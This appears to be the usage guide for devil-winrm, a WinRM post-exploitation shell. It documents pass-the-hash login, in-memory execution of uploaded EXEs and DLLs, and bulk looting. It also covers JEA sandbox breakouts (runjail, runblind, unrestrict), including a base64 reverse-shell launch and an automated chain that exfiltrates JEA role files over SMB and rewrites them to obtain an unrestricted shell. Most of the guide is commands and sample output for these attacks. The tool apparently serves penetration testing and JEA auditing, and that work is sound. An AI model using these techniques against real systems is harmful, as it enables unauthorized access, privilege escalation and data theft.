# Usage Guide

## Authentication Methods

### NTLM Authentication

```bash
devil-winrm -i <IP> -u <USERNAME> -p <PASSWORD>
```

### Kerberos Authentication

Kerberos authentication supports both password-based and ticket-based authentication.

#### Generate hosts file entry

Use `netexec` to generate a hosts file entry for the target domain.

```bash
netexec smb sevenkingdoms.local --generate-hosts-file hosts.txt
```

Copy the content of `hosts.txt` to your `/etc/hosts` file.

> [!IMPORTANT]
> If you are adding an entry manually, ensure you follow the correct format for subdomains and fully qualified domain names (FQDNs). Kerberos uses SPNEGO, which relies on a specific algorithm to resolve hostnames. For more details, see [SPNEGO algorithm to resolve host names](https://www.ibm.com/docs/en/samfm/8.0.1?topic=spnego-algorithm-resolve-host-names).
>
> The format is as follows:
>
> ```
> <IP> fully_qualified_hostname short_name
> <IP> kingslanding.sevenkingdoms.local sevenkingdoms.local kingslanding
> ```

#### Generate krb5.conf file

Use `netexec` to generate a `krb5.conf` file for the target domain.

```bash
netexec smb sevenkingdoms.local --generate-krb5-file krb5.conf
```

Sample `krb5.conf` file can be found [here](https://github.com/Gromak123/devil-winrm/blob/main/docs/sample/krb5.conf).

#### Password-based Kerberos Authentication

This will request a Kerberos ticket and store it in memory for the session.

```bash
devil-winrm -i <IP> -u <USERNAME> -p <PASSWORD> --kerberos
```

#### Ticket-based Kerberos Authentication

If you already have a Kerberos ticket (e.g., from `kinit`), you can use it directly without providing a password.

Specify the `KRB5CCNAME` and `KRB5_CONFIG` environment variables to point to your Kerberos ticket cache and configuration file, respectively.

```bash
export KRB5CCNAME=/path/to/your/krb5cc_file
export KRB5_CONFIG=/path/to/your/krb5.conf
# By default, the ticket cache is stored in `/tmp/krb5cc_<UID>` on Unix-like systems.
# By default, the Kerberos configuration file is located at `/etc/krb5.conf` on Unix-like systems.
```

Then, you can run the command without providing a username or password:

```bash
devil-winrm -i <IP> --kerberos
```

> [!IMPORTANT]
> Make sure when you use a cache ticket, the `SPN` i.e `Service principal` is set correctly. The `SPN` is usually in the format of `http/<hostname>` or `cifs/<hostname>`. The hostname should _always_ be in lowercase.

The tool also supports direct authentication (without setting `KRB5CCNAME`) when passing username and password, which will request a ticket for the user and use it for authentication.

```bash
devil-winrm -i <IP> -u <USERNAME> -p <PASSWORD> --kerberos
```

Optionally, you can specify the Kerberos realm and SPN prefix/hostname
If you have a Kerberos ticket, you can use it with the following options:

```bash
devil-winrm -i <IP> -u <USERNAME> --kerberos --no-pass --spn-prefix <SPN_PREFIX> --spn-hostname <SPN_HOSTNAME>
```

### Pass-the-Hash Authentication

If you have the NTLM hash of the user's password, you can use it for authentication without needing the plaintext password.

```bash
devil-winrm -i <IP> -u <USERNAME> -H <NTLM_HASH>
```

### Certificate Authentication

If you want to use certificate-based authentication, you can specify the private key and certificate files in PEM format.

```bash
devil-winrm -i <IP> -u <USERNAME> --priv-key-pem <PRIVATE_KEY_PEM_PATH> --cert-pem <CERT_PEM_PATH>
```

## Connection Options

### Using SSL

This will use port 5986 for SSL connections by default. If you want to use a different port, you can specify it with [custom port option](#using-custom-port).

```bash
devil-winrm -i <IP> -u <USERNAME> -p <PASSWORD> --ssl
```

### Using Custom URI

If the target server has a custom WinRM URI, you can specify it using the `--uri` option. This is useful if the WinRM service is hosted on a different path than the default.

```bash
devil-winrm -i <IP> -u <USERNAME> -p <PASSWORD> --uri <CUSTOM_URI>
```

### Using Custom Port

If the target server is using a non-standard port for WinRM, you can specify the port using the `--port` option. The default port for WinRM over HTTP is 5985, and for HTTPS it is 5986.

```bash
devil-winrm -i <IP> -u <USERNAME> -p <PASSWORD> --port <PORT>
```

## Logging and Debugging

Logging will create a log file in the current directory named `devil-winrm.log`.

```bash
devil-winrm -i <IP> -u <USERNAME> -p <PASSWORD> --log
```

### Debugging

If Debug mode is enabled, it will also log debug information, including debug messages and stack traces from libraries used by the tool.

```bash
devil-winrm -i <IP> -u <USERNAME> -p <PASSWORD> --debug
```

Debugging for kerberos authentication can be enabled by setting the `KRB5_TRACE` environment variable to a file path where you want to log the Kerberos debug information.

```bash
export KRB5_TRACE=/path/to/kerberos_debug.log
```

or you can set it to `stdout` to print the debug information to the console.

```bash
export KRB5_TRACE=/dev/stdout devil-winrm -i <IP> -u <USERNAME> -p <PASSWORD> --kerberos
```

## Interactive Shell

Once you have successfully authenticated, you will be dropped into an interactive shell where you can execute commands on the remote Windows machine.

```bash
╭────────────────────────────────────────────────────────────╮
│  ______           _ _        _    _ _      _________  ___   │
│  |  _  \         (_) |      | |  | (_)     | ___ \  \/  |   │
│  | | | |_____   ___| |______| |  | |_ _ __ | |_/ / .  . |   │
│  | | | / _ \ \ / / | |______| |/\| | | '_ \|    /| |\/| |   │
│  | |/ /  __/\ V /| | |      \  /\  / | | | | |\ \| |  | |   │
│  |___/ \___| \_/ |_|_|       \/  \/|_|_| |_\_| \_\_|  |_/   │
│                                                            │
│                     JEAilbreak Edition v1.0 by @Gromak123  │
╰────────────────────────────────────────────────────────────╯
[*] Connecting to 192.168.1.100:5985 as Administrator ...
PS C:\Users\Administrator\Documents> █
```

You can execute commands just like you would in a normal Windows command prompt. To exit the interactive shell, type `exit` or press `Ctrl+D`.
If you want to cancel a command that is currently running, you can use `Ctrl+C`.

### Menu Commands

Inside the interactive shell, you can use the following commands:

```bash
Menu:
[+] services                                                - Show the running services (except system services)
[+] upload <local_path|pattern|dir> <remote_path>           - Upload a file, a wildcard (*.txt), or a whole directory (recursive)
[+] download <remote_path|pattern|dir> <local_path>         - Download a file, a wildcard (*.jpg), or a whole directory (recursive)
[+] loadps <local_path>.ps1                                 - Load PowerShell functions from a local script
[+] runps <local_path>.ps1                                  - Run a local PowerShell script on the remote host
[+] loaddll <local_path>.dll                                - Load a local DLL (in-memory) as a module on the remote host
[+] runexe <local_path>.exe [args]                          - Upload and execute (in-memory) a local EXE on the remote host
[+] runjail [-m <method>] <command> [args]                  - Capture output outside the JEA allowlist (12 techniques: .NET/Start-Process/WMI/CIM/*-Service(SYSTEM)/external-shell/lolbin/copyitem/funcwrap)
[+] runblind [-m <method>] <command> [args]                 - Fire-and-forget execution, no output capture (any of the 10 spawn techniques) - works even in NoLanguage
[+] jailbreak                                               - List every jailbreak technique and which are usable here (advanced: force one with -m <method>)
[+] unrestrict [-m <technique>]                             - Persistent full-access shell: nested runspace (FullLanguage) OR backed by a jailbreak technique (Constrained/NoLanguage)
[+] escalate                                                - LPE: upgrade an existing 'unrestrict' to a real persistent FullLanguage runspace
[+] jail                                                    - Switch back to the JEA-restricted runspace after 'unrestrict'
[+] jea-audit                                               - Audit the endpoint: LanguageMode, identity, and visible cmdlets/functions/aliases
[+] !<local_command>                                        - Run a command on your local machine without leaving the shell
[+] menu                                                    - Show this menu
[+] clear, cls                                              - Clear the screen
[+] exit                                                    - Exit the shell
```

In a JEA session, `menu` only lists what is actually usable in the current mode; commands that need a full/unrestricted session (upload, download, loadps, runps, loaddll, runexe, services) are shown separately as unavailable until you `unrestrict`.

### Auditing a JEA / constrained endpoint (`jea-audit`)

`jea-audit` is a **security assessment** of the endpoint you are connected to — run it first, before `runjail`/`unrestrict`. It enumerates what the role exposes (visible cmdlets, functions, aliases, PowerShell providers, and `VisibleExternalCommands`), resolves the **run-as identity and its privilege** (SYSTEM / local admin / virtual account), reads the session `LanguageMode`, and cross-references everything against [Microsoft's documented JEA escape vectors](https://learn.microsoft.com/en-us/powershell/scripting/security/remoting/jea/security-considerations). It runs in **any** `LanguageMode` — under `Constrained`/`NoLanguage`, where raw-.NET probes are blocked, it falls back to purely structured enumeration (and resolves identity via `whoami` if that external command is visible) instead of aborting.

```bash
[jea-ops]: PS> jea-audit
```

It prints:

- a **facts panel** (identity, privilege, `LanguageMode`, exposure counts, providers, external commands);
- **severity-scored findings** (`critical`/`high`/`medium`/`low`/`info`), each with *why it's dangerous* and *how to abuse it*. Two worth calling out:
  - **Arbitrary file write** (a visible `Copy-Item`/`Set-Content`/`Move-Item`/`Out-File`/`New-Item`/`Add-Content`, or an alias to one) is `critical` when the run-as is admin/SYSTEM — with any writable file you can overwrite a service/scheduled-task EXE, plant a search-order-hijack DLL next to a privileged exe, rewrite a privileged app's config, or drop a payload in the Startup folder → code exec (often SYSTEM) on the next start/reboot/reload. The same primitive reads protected files too.
  - The **alternate/default session-configuration bypass** is actually *tested*, not guessed: a JEA deployment commonly locks down one named endpoint while leaving the built-in defaults (`microsoft.powershell`, `microsoft.powershell32`, `microsoft.powershell.workflow`) registered and unrestricted, so the audit opens each on the same connection and reports a **confirmed** finding (reachable + admin → `critical`; reachable but less privileged → `high`; or a confirmed negative → `info`).
  - Other examples: a visible `Start-Process` (arbitrary program as the run-as account), `Start-Job` (escapes `ConstrainedLanguage` — jobs run in a fresh unrestricted runspace), `Update-TypeData`/`Update-FormatData` (ScriptBlock injection in `FullLanguage`), the `Certificate` provider (private keys). **Severity always reflects confirmed exploitability** — e.g. the `LanguageMode` finding is only `high` when a spawn primitive is actually reachable *here* (and names the exact `runjail` route); a locked-down `NoLanguage` role with nothing reachable is `info`, not a scary-but-false `high`.
- the **breakout techniques usable right now** on this endpoint (which `runjail`/`unrestrict` will pick from).

This turns a JEA endpoint from a black box into a mapped attack surface before you touch `runjail`/`unrestrict`.

### Running local commands (`!`)

Prefix any line with `!` to run it on **your own machine** without leaving the remote shell — handy for a quick local lookup, staging a payload, or starting a listener mid-session:

```bash
PS C:\Users\Administrator\Documents> !ls -la ./loot
PS C:\Users\Administrator\Documents> !cat notes.txt
```

### Show Running Services

You can list the running services (except system services) on the remote host using the `services` command. This will display a list of services that are currently running, which can be useful for post-exploitation tasks.

```bash
PS C:\Users\Administrator\Documents> services
```

### File Transfer

You can upload and download a single file:

```bash
PS C:\Users\Administrator\Documents> upload <local_path> <remote_path>
PS C:\Users\Administrator\Documents> download <remote_path> <local_path>
```

Both also accept a **wildcard** or a **whole directory** — files are transferred
one by one (no zipping), and if one is denied/locked the rest still go through:

```bash
# Wildcards (that folder only, non-recursive)
PS C:\...> download C:\loot\*.jpg .\loot            # all .jpg into ./loot
PS C:\...> upload ./payloads/*.exe C:\Windows\Temp  # all local .exe

# Whole directory (recursive; the tree is recreated on the other side)
PS C:\...> download C:\inetpub\wwwroot .\www        # pull the whole site
PS C:\...> upload ./toolkit C:\Windows\Temp\tk      # push a whole folder
```

For a wildcard/directory the second argument is the destination **folder**;
missing local/remote subdirectories are created automatically. A per-file
progress bar and MD5 verification apply to each file, and a summary
(`Downloaded 12/13 file(s); 1 failed.`) is printed at the end.

### Loading PowerShell Scripts (Dot Sourcing)

You can load PowerShell functions from a local script file into the interactive shell using the `loadps` command. This allows you to use custom PowerShell functions defined in your script. This method is known as "dot sourcing".

This can be helpful when using tools like `PowerView` or `PowerUp` that provide a set of PowerShell functions for post-exploitation tasks.

```bash
PS C:\Users\Administrator\Documents> loadps <local_path>.ps1
```

These functions will be added to Command Suggestions so you can use them directly using the `Tab` key for auto-completion.

The help command can be used to get more information about the available commands in the interactive shell.

```bash
PS C:\Users\Administrator\Documents> Get-Help <LoadedFunctionName> # or help <LoadedFunctionName>
```

### Running Local PowerShell Scripts

You can run a local PowerShell script on the remote host using the `runps` command. This will read the contents of the specified PowerShell script file and execute it on the remote machine.

```bash
PS C:\Users\Administrator\Documents> runps <local_path>.ps1
```

### Loading Local DLLs as PowerShell Modules

You can load a local DLL file as a module on the remote host using the `loaddll` command. This will upload the specified DLL file in-memory and load it as a module. Note that this uses .NET's Reflection to load the DLL, so it may not work with all DLL files.

This can be helpful when using tools like [ADModule](https://github.com/samratashok/ADModule).

These Commands/Commandlets will be added to Command Suggestions so you can use them directly using the `Tab` key for auto-completion.

```bash
PS C:\Users\Administrator\Documents> loaddll <local_path>.dll
```

### Executing Local EXEs on the Remote Host

You can upload and execute a local EXE file on the remote host using the `runexe` command. This will upload the specified EXE file in-memory and execute it with optional arguments. Note that this uses .NET's Reflection to load and execute the EXE, so it may not work with all EXE files.

This can be helpful when using tools present in [SharpCollection](https://github.com/Flangvik/SharpCollection).

```bash
PS C:\Users\Administrator\Documents> runexe <local_path>.exe [args]
```

## Just Enough Administration (JEA) / Constrained Endpoints

If the account you're connecting with is restricted to a JEA (Just Enough Administration) session configuration instead of the default `Microsoft.PowerShell` endpoint, use `-N`/`--configuration-name` to target it — this is the equivalent of PowerShell's `Enter-PSSession -ComputerName <host> -ConfigurationName <endpoint>`.

```bash
devil-winrm -i <IP> -u <USERNAME> -p <PASSWORD> -N <jea-endpoint-name>
```

Passing `-N` always switches the interactive shell into a JEA-compatible execution mode — the tool takes you at your word that a specific `-ConfigurationName` means a constrained endpoint, rather than trying to probe/guess (a JEA role capability can restrict its `VisibleCmdlets`/`VisibleFunctions` allowlist completely independently of `LanguageMode`, so a language-mode probe alone isn't a reliable way to detect this):

```bash
[%] Using JEA-compatible execution mode for configuration 'jea-ops'.
[%] LanguageMode: FullLanguage
[*] FullLanguage detected: even if most cmdlets are hidden by this JEA role, raw .NET still
works. Try 'runjail <command>' for a one-off, or 'unrestrict' to break out into a full
unrestricted runspace for the rest of the session.
[jea-ops]: PS> █
```

`LanguageMode` is checked and printed once at connection time, purely as information — it does **not** decide whether JEA-compatible mode is used (that's always the case once `-N` is given). It tells you whether the endpoint additionally restricts the PowerShell language itself (`NoLanguage`/`ConstrainedLanguage`) on top of its `VisibleCmdlets` allowlist, or leaves it as `FullLanguage`. This distinction matters a lot in practice: a JEA role capability can restrict which *named commands* are visible without touching `LanguageMode` at all, and it's common (and a known JEA misconfiguration) to end up on an endpoint that reports `FullLanguage` while hiding almost every cmdlet — in that case, raw .NET (`[Type]::Method(...)` syntax) is entirely unaffected, since VisibleCmdlets only gates command-name resolution, not language-level constructs.

In this mode:

- Commands are sent directly to the remote endpoint via a raw script pipeline (no `Invoke-Expression`/`Out-String` wrapping, since neither is guaranteed to be exposed by a JEA role capability — the only cmdlets guaranteed visible by default are `Exit-PSSession`, `Get-Command`, `Get-FormatData`, `Get-Help`, `Measure-Object`, `Out-Default`, `Select-Object`), and the objects returned are rendered client-side as `Key=Value` pairs instead of a fully formatted PowerShell table.
- The prompt won't show a real working directory unless `Get-Location` is exposed by the endpoint — if it isn't, you'll see `[<endpoint-name>]: PS>` instead, matching the native `Enter-PSSession -ConfigurationName` prompt.
- `upload`, `download`, `loadps`, `runps`, `loaddll`, and `runexe` all rely on running non-trivial local scripts (or, for `loaddll`/`runexe`, .NET reflection) on the target, which requires at least `ConstrainedLanguage` — a strict `NoLanguage` JEA endpoint will reject them. This isn't a bug to work around; it's JEA doing its job. The tool doesn't block these commands upfront — it lets the endpoint reject them and prints the resulting error.

### Working around an overly permissive JEA role (`runjail` / `unrestrict`)

A JEA role's `VisibleCmdlets`/`VisibleFunctions` only gate *named commands*. Under `FullLanguage`, raw .NET type/member access (`[Type]::Method(...)`, `[Type]::new()`) isn't a "command" at all, so it's completely unaffected — and even under `Constrained`/`NoLanguage`, a handful of structured, non-scripted spawn paths (WMI/CIM, services, scheduled tasks, external commands) still work. `runjail`/`runblind`/`unrestrict` package all of that into a single **13-technique registry** — see the [Jailbreak Techniques table](../README.md#-jailbreak-techniques) in the README for what each one needs and which `LanguageMode`s it works under.

- **`runjail <command> [args]`** runs one command *outside* the JEA allowlist and **captures its output**. It auto-selects a validated technique by `LanguageMode` + visible cmdlets (run `jea-audit` to see which are available here), or force one with `-m <name>`:

  ```bash
  [jea-ops]: PS> jailbreak                 # list every technique + what's usable here
  [jea-ops]: PS> runjail whoami /all       # auto-picked
  [jea-ops]: PS> runjail -m cim ipconfig /all   # forced
  ```

  Every technique is **error-isolated**: if one fails, it's reported and you drop back to the prompt to try another (`-m`), never crashing the shell. Output is captured via a self-cleaning temp file and rendered identically regardless of which technique carried it.

  > **Validated end-to-end against a real WinRM JEA lab** (`FullLanguage`/`ConstrainedLanguage`/`NoLanguage` + kitchen-sink + fully-hidden endpoints). The classic `Start-Job`/`Register-ScheduledJob`/`Invoke-Command`-loopback/`Add-Type`/COM escapes were **empirically confirmed dead** on a modern endpoint (language-mode taint; a `String`→`ScriptBlock` bind is blocked in ConstrainedLanguage; the virtual run-as account has no outbound credentials for a loopback) — the tool doesn't ship them, but `jea-audit` still flags those cmdlets with the mitigation noted.

- **`runblind <command> [args]`** runs a payload on the target with **no output capture** — for a reverse shell, adding a user, disabling a control, etc. It spawns the payload via a single **structured** cmdlet (`Invoke-WmiMethod` → `Start-Process` → `New-Service`), which works even under `NoLanguage`. Use it when there's a usable spawn primitive but no readable output channel, or when you don't need the output:

  ```bash
  [jea-ops]: PS> runblind powershell -w hidden -e <base64-reverse-shell>
  ```

- **`unrestrict`** creates a brand-new nested PowerShell `Runspace` (`[runspacefactory]::CreateRunspace()`) living inside the same process as the JEA session, with PowerShell's *default* configuration instead of the JEA role's — i.e. full, unrestricted cmdlet access, running as the JEA endpoint's own run-as account. Every command you type afterward is transparently routed into that runspace (shown by an `[UNRESTRICTED]` tag in the prompt) until you run **`jail`** to switch back to the JEA-restricted runspace:

  ```bash
  [jea-ops]: PS> unrestrict
  [*] Attempting to break out into an unrestricted runspace...
  [+] Unrestricted. Every command now runs in a fresh, non-JEA runspace with full cmdlet access. Use 'jail' to switch back.
  [UNRESTRICTED] PS> Get-Process
  ...
  [UNRESTRICTED] PS> jail
  [+] Back in the JEA-restricted runspace.
  [jea-ops]: PS>
  ```

`unrestrict` (the persistent breakout) relies on the *current* session being `FullLanguage` — under genuine `NoLanguage`/`ConstrainedLanguage` endpoints, instantiating `[runspacefactory]` is blocked by the engine, so `unrestrict` fails and points you at the one-off `runjail` bypass that *is* usable there (WMI/CIM/`New-Service`). `runjail`/`runblind` work under `ConstrainedLanguage` and `NoLanguage` via those structured spawns. None of this is an exploit specific to this tool — these are well-documented JEA design considerations (see [JEA security considerations](https://learn.microsoft.com/en-us/powershell/scripting/security/remoting/jea/security-considerations)); run `jea-audit` to see exactly which escape vectors a given endpoint leaves open, and why.

#### The last resort: `unrestrict -m conf` (rewrite the JEA role, then reconnect)

Some endpoints expose **nothing usable** — no spawn cmdlet, no external command, no LOLBin — only, say, `Copy-Item`. There's no one-click bypass there… except that **arbitrary write as the admin run-as reaches the JEA config itself**. JEA **re-reads a role's capability file (`.psrc`) on every new session**, so writing a shell into it and reconnecting lands you in an escapable session. `unrestrict -m conf` does the **whole chain automatically**:

1. **Discovers** the config — `Get-PSSessionConfiguration` → the `.pssc`'s `RoleDefinitions` → `<role>.psrc` under the module path; then known default locations; then, when *every* enumeration cmdlet is hidden, a **`Copy-Item -WhatIf` search** (`Copy-Item -Path 'C:\…\*.psrc' -Destination … -WhatIf` resolves the wildcard and reports the matched path *without copying* — it works with **only `Copy-Item` visible**, and the tool captures the host output it emits); finally a path you supply;
2. **Stands up a local SMB share**, OS-adaptively — `New-SmbShare` on a Windows operator (reuses the running SMB service, so no port-445 bind), or impacket's SMB server on Linux;
3. **Exfils** each original config file onto that share via `Copy-Item` (which also *confirms* the path exists) and **parses + modifies** it: the role `.psrc` is rewritten permissive (`VisibleCmdlets = '*'` + `cmd.exe`/`powershell.exe` in `VisibleExternalCommands` — re-read live), and the `.pssc` is best-effort flipped to **`FullLanguage`** (to aim for a persistent-runspace `unrestrict`; usually plugin-cached, so it may need a WinRM restart to take — the `.psrc` rewrite is the live part);
4. **Backs up** each original to `<path>.dwrbak`, **overwrites** it (from the share), and **reconnects** — the fresh session now has a shell → `externalcmd`/`runjail`/`unrestrict` (or a full runspace if `FullLanguage` took), **even though the session was `NoLanguage` with only `Copy-Item`**.

The trigger is **your own reconnect** — no reboot, no external callback, no dependency on any installed product. Just run it:

```bash
[svc_jea]: PS> unrestrict -m conf
[*] Discovered role config(s): C:\Program Files\WindowsPowerShell\Modules\<Mod>\RoleCapabilities\<Role>.psrc
[*] Hosting a local SMB share at \\10.0.0.5\dwrAb12 for the target to pull from.
[+] Rewrote role config C:\...\RoleCapabilities\<Role>.psrc.
[*] Reconnecting to 'fs01' to pick up the rewritten role...
[+] Reconnected -- the endpoint now exposes a shell/LOLBin. runjail / unrestrict are usable.
[UNRESTRICTED:externalcmd] PS> whoami
```

You can override any step: `unrestrict -m conf <target.psrc>` pins the path (share still auto-hosted); `unrestrict -m conf <source.psrc> <target.psrc>` is fully manual (your own share, no auto-host). If the auto share can't start (no local-admin for `New-SmbShare`, no impacket, or the target can't route back to you), it degrades to a direct `Set-Content` write when that cmdlet is visible, else prints the `.psrc` for you to host.

> **Caveats worth knowing** (surfaced honestly by the tool): the target's JEA run-as is a *virtual account*, so it reaches your share as the **machine account / guest** — the share must allow that (the tool grants the share dir `Everyone:RX` on NTFS, but the *target's* client may still block insecure guest logons, in which case it degrades to manual); and whether the role `.psrc` is re-read on reconnect without a WinRM restart is deployment-specific. The `.psrc`-rewrite path is **validated end-to-end** against a role-based, `Copy-Item`-only lab session; the auto-hosted-SMB round-trip depends on your network and should be confirmed in your own lab.

> **Running manual cmdlets in `NoLanguage`.** A `NoLanguage` JEA session rejects raw command text (`add_script`), so typing e.g. `Copy-Item -Path … -Destination …` used to fail with *"The syntax is not supported by this runspace."* The shell now dispatches a lone cmdlet **structured** (the only form `NoLanguage` accepts), so the manual vectors `jea-audit` points at — `Copy-Item` plants/hijacks/loot, the `-WhatIf` `.psrc` search — actually run, and host output (`Write-Host`, `-WhatIf`) is surfaced via a capturing host. Pipelines/operators/variables still can't run there (nothing can) — use `runjail`/`unrestrict` for those.

## Additional Options

### Using No Colors

If you want to disable colored output in the terminal, you can use the `--no-colors` option. This is useful for logging or when your terminal does not support colors.

```bash
devil-winrm -i <IP> -u <USERNAME> -p <PASSWORD> --no-colors
```

### Using No Password Prompt

```bash
devil-winrm -i <IP> -u <USERNAME> --no-pass
```
